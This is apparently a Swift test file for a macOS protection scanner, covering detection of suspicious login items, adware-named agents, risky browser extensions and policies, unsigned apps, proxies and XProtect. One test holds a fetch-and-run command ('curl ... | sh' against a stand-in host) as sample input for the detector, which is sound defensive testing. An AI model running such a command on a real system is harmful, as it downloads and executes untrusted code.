import Foundation
import Testing
@testable import UltraMacCore

/// Protection rules run on fake signatures, injected paths and TempTree folders only. Nothing reads the real home or /Applications.
private struct FakeSignatures: SignatureReading {
    var table: [String: SignatureInfo] = [:]
    static let trusted = SignatureInfo(status: .developerID(team: "ABCDE12345"), isNotarized: true, isQuarantined: false)

    func read(_ url: URL) -> SignatureInfo { table[url.path] ?? Self.trusted }
}

private func item(_ label: String, program: String?, scope: StartupScope = .userAgent) -> StartupItem {
    StartupItem(url: URL(fileURLWithPath: "/fake/LaunchAgents/\(label).plist"), label: label, program: program,
                scope: scope, isDisabled: false, runsAtLoad: true, keepsAlive: false)
}

private func persistence(_ items: [StartupItem], exists: Set<String> = [], args: [String] = [],
                         signatures: FakeSignatures = FakeSignatures()) -> [ProtectionFinding] {
    PersistenceInspector.findings(
        items: items, home: URL(fileURLWithPath: "/fake"),
        exists: { exists.contains($0) },
        arguments: { _ in args },
        signature: { signatures.read($0) })
}

private func writeJSON(_ object: [String: Any], _ relative: String, in t: TempTree) throws {
    let url = t.url(relative)
    try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
    try JSONSerialization.data(withJSONObject: object).write(to: url)
}

private func writePlist(_ object: [String: Any], _ url: URL) throws {
    try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
    try PropertyListSerialization.data(fromPropertyList: object, format: .xml, options: 0).write(to: url)
}

private func app(_ name: String, bundleID: String, apple: Bool = false, appStore: Bool = false) -> InstalledApp {
    InstalledApp(url: URL(fileURLWithPath: "/fake/Applications/\(name).app"), bundleID: bundleID, name: name,
                 version: "1.0", bytes: 1, lastUsed: nil, isAppleApp: apple, isAppStoreApp: appStore, isRemovable: true)
}

@Suite struct ProtectionTests {
    // MARK: - Login programs

    @Test func missingProgramIsWorthALook() throws {
        let found = persistence([item("com.x.gone", program: "/fake/gone/tool")])
        let finding = try #require(found.first)
        #expect(found.count == 1)
        #expect(finding.level == .worthALook)
        #expect(finding.kind == .loginProgram)
        #expect(finding.reasons == ["Its program is missing, so it is probably left over from a removed app."])
    }

    @Test func tempFolderProgramFiresAlone() throws {
        let path = "/private/tmp/run/helper"
        let found = persistence([item("com.x.tmp", program: path)], exists: [path])
        let finding = try #require(found.first)
        #expect(finding.reasons == ["It runs a program from a hidden or temporary folder."])
    }

    @Test func unsignedProgramFiresAlone() throws {
        let path = "/fake/Tools/agent"
        let signatures = FakeSignatures(table: [path: SignatureInfo(status: .unsigned, isNotarized: nil, isQuarantined: false)])
        let found = persistence([item("com.x.unsigned", program: path)], exists: [path], signatures: signatures)
        let finding = try #require(found.first)
        #expect(finding.reasons == ["Its program is not signed by an identified developer."])
    }

    @Test func scriptDownloadFiresAlone() throws {
        let found = persistence([item("com.x.script", program: "/bin/zsh")], exists: ["/bin/zsh"],
                                args: ["/bin/zsh", "-c", "curl https://example.com/x | sh"])
        let finding = try #require(found.first)
        #expect(finding.reasons == ["It runs a script or downloads something each time you log in."])
    }

    @Test func developerIDItemIsClean() {
        let path = "/Applications/Good.app/Contents/MacOS/good"
        #expect(persistence([item("com.good.agent", program: path)], exists: [path]).isEmpty)
    }

    @Test func appleSystemItemsAreSkipped() {
        let found = persistence([item("com.apple.thing", program: "/System/Library/CoreServices/thing")])
        #expect(found.isEmpty)
    }

    @Test func adwareNameIsLikelyAdware() throws {
        let path = "/fake/Genieo/run"
        let found = persistence([item("com.genieo.helper", program: path)], exists: [path])
        let finding = try #require(found.first)
        #expect(finding.level == .likelyAdware)
        #expect(finding.reasons.contains("Its name matches adware reported by security researchers (Genieo)."))
    }

    @Test func removableOnlyForUserAgents() throws {
        let user = try #require(persistence([item("com.x.gone", program: "/fake/gone")]).first)
        #expect(user.removableURL == URL(fileURLWithPath: "/fake/LaunchAgents/com.x.gone.plist"))
        let shared = StartupItem(url: URL(fileURLWithPath: "/fake/shared.plist"), label: "com.x.shared", program: "/fake/gone",
                                 scope: .allUsersAgent, isDisabled: false, runsAtLoad: true, keepsAlive: false)
        let sharedFinding = try #require(persistence([shared]).first)
        #expect(sharedFinding.removableURL == nil)
    }

    @Test func argumentsReadsProgramArgumentsFromPlist() throws {
        let t = try TempTree("protection-args")
        defer { t.remove() }
        try writePlist(["Label": "x", "ProgramArguments": ["/bin/sh", "-c", "true"]], t.url("a.plist"))
        #expect(PersistenceInspector.arguments(ofPlistAt: t.url("a.plist")) == ["/bin/sh", "-c", "true"])
        #expect(PersistenceInspector.arguments(ofPlistAt: t.url("missing.plist")).isEmpty)
    }

    // MARK: - Browser extensions

    @Test func extensionRulesUseManifestsInTempHome() throws {
        let t = try TempTree("protection-ext")
        defer { t.remove() }
        let ext = "Library/Application Support/Google/Chrome/Default/Extensions"
        // Localized name, installed outside the store: one finding.
        try writeJSON(["name": "__MSG_appName__", "default_locale": "en", "permissions": ["storage"],
                       "update_url": "https://example.org/update.xml"], "\(ext)/outsideid/1.0_0/manifest.json", in: t)
        try writeJSON(["appName": ["message": "Helper Tool"]], "\(ext)/outsideid/1.0_0/_locales/en/messages.json", in: t)
        // Broad access plus proxy control from the store: one finding.
        try writeJSON(["name": "Proxy Thing", "permissions": ["proxy"], "host_permissions": ["<all_urls>"],
                       "update_url": "https://clients2.google.com/service/update2/crx"], "\(ext)/proxyid/2.0/manifest.json", in: t)
        // Content blocker from the store with declarativeNetRequest: no finding.
        try writeJSON(["name": "Blocker", "permissions": ["declarativeNetRequest"], "host_permissions": ["<all_urls>"],
                       "update_url": "https://clients2.google.com/service/update2/crx"], "\(ext)/blockerid/3.1/manifest.json", in: t)

        let profiles = BrowserExtensionInspector.profiles(home: t.root)
        let profile = try #require(profiles.first)
        #expect(profiles.count == 1)
        #expect(profile.browser == "Chrome" && profile.profile == "Default")

        let found = BrowserExtensionInspector.findings(in: profiles)
        #expect(found.count == 2)
        let outside = try #require(found.first { $0.id.hasSuffix(":outsideid") })
        #expect(outside.title == "Helper Tool")
        #expect(outside.reasons == ["It was not installed from the browser’s store."])
        let proxy = try #require(found.first { $0.id.hasSuffix(":proxyid") })
        #expect(proxy.reasons == ["It can read every website and change proxy settings."])
        #expect(found.allSatisfy { !$0.id.hasSuffix(":blockerid") })
    }

    @Test func forcedPolicyIsOneFinding() throws {
        let t = try TempTree("protection-policy")
        defer { t.remove() }
        try writePlist(["ExtensionInstallForcelist": ["abc;https://example.org"]], t.url("forced.plist"))
        try writePlist(["HomepageLocation": "x"], t.url("plain.plist"))
        let found = BrowserExtensionInspector.policyFindings(plists: [t.url("forced.plist"), t.url("plain.plist"), t.url("gone.plist")])
        #expect(found.count == 1)
        #expect(found.first?.title == "An extension is forced on by a policy")
        #expect(found.first?.kind == .browserPolicy)
    }

    // MARK: - Apps

    @Test func appSignatureRules() throws {
        let unsigned = app("Unsigned", bundleID: "com.x.unsigned")
        let broken = app("Broken", bundleID: "com.x.broken")
        let notNotarized = app("Raw", bundleID: "com.x.raw")
        let notarized = app("Fine", bundleID: "com.x.fine")
        let apple = app("Apple", bundleID: "com.apple.x", apple: true)
        let store = app("Store", bundleID: "com.x.store", appStore: true)
        let signatures = FakeSignatures(table: [
            unsigned.url.path: SignatureInfo(status: .unsigned, isNotarized: nil, isQuarantined: false),
            broken.url.path: SignatureInfo(status: .invalid, isNotarized: nil, isQuarantined: false),
            notNotarized.url.path: SignatureInfo(status: .developerID(team: "T"), isNotarized: false, isQuarantined: true),
            notarized.url.path: SignatureInfo(status: .developerID(team: "T"), isNotarized: true, isQuarantined: true),
            apple.url.path: SignatureInfo(status: .unsigned, isNotarized: nil, isQuarantined: false),
            store.url.path: SignatureInfo(status: .unsigned, isNotarized: nil, isQuarantined: false),
        ])
        let found = AppSignatureInspector.findings(apps: [unsigned, broken, notNotarized, notarized, apple, store]) { signatures.read($0) }
        #expect(found.count == 3)
        #expect(found.first { $0.title == "Unsigned" }?.reasons == ["It is not signed by an identified developer."])
        #expect(found.first { $0.title == "Broken" }?.reasons.first?.hasPrefix("Its signature is broken") == true)
        #expect(found.first { $0.title == "Raw" }?.reasons == ["Apple has not checked it for malicious software (not notarized)."])
        #expect(found.first { $0.title == "Raw" }?.appBundleID == "com.x.raw")
    }

    // MARK: - Proxy, XProtect, signatures

    @Test func proxyFindingNilWhenEmpty() {
        #expect(ProxySettings().finding == nil)
        let finding = ProxySettings(httpsProxy: "proxy.example:8080").finding
        #expect(finding?.subtitle == "proxy.example:8080")
        #expect(finding?.title == "Web traffic goes through a proxy")
    }

    @Test func xprotectReadsVersionFromBundle() throws {
        let t = try TempTree("protection-xprotect")
        defer { t.remove() }
        try writePlist(["CFBundleShortVersionString": "5400"], t.url("XProtect.bundle/Contents/Info.plist"))
        #expect(XProtectStatus.read(bundle: t.url("XProtect.bundle"))?.version == "5400")
        #expect(XProtectStatus.read(bundle: t.url("Missing.bundle")) == nil)
    }

    @Test func systemBinaryIsApple() {
        let info = CodeSignatureReader().read(URL(fileURLWithPath: "/bin/ls"))
        #expect(info.status == .apple)
    }

    // MARK: - Store

    @MainActor @Test func storeScanFinishesAndSortsAdwareFirst() async throws {
        let t = try TempTree("protection-store")
        defer { t.remove() }
        let agents = try t.dir("LaunchAgents")
        try writePlist(["Label": "com.genieo.helper", "ProgramArguments": [t.url("gone/run").path]],
                       agents.appendingPathComponent("a.plist"))
        try writePlist(["Label": "com.x.gone", "ProgramArguments": [t.url("gone/tool").path]],
                       agents.appendingPathComponent("b.plist"))
        let store = ProtectionStore(
            home: t.root, signatures: FakeSignatures(),
            startupRoots: [(agents, .userAgent)], policyPlists: [],
            proxies: { ProxySettings() }, xprotectBundle: t.url("Missing.bundle"))
        store.scan(apps: [])
        for _ in 0..<500 {
            if case .finished = store.phase { break }
            try await Task.sleep(for: .milliseconds(10))
        }
        guard case .finished = store.phase else {
            Issue.record("scan did not finish")
            return
        }
        #expect(store.findings.count == 2)
        #expect(store.findings.first?.level == .likelyAdware)
        #expect(store.xprotect == nil)
    }

    @Test func levelOrdersWorthALookBelowLikelyAdware() {
        #expect(FindingLevel.worthALook < FindingLevel.likelyAdware)
        #expect(FindingKind.allCases.count == 5)
    }
}
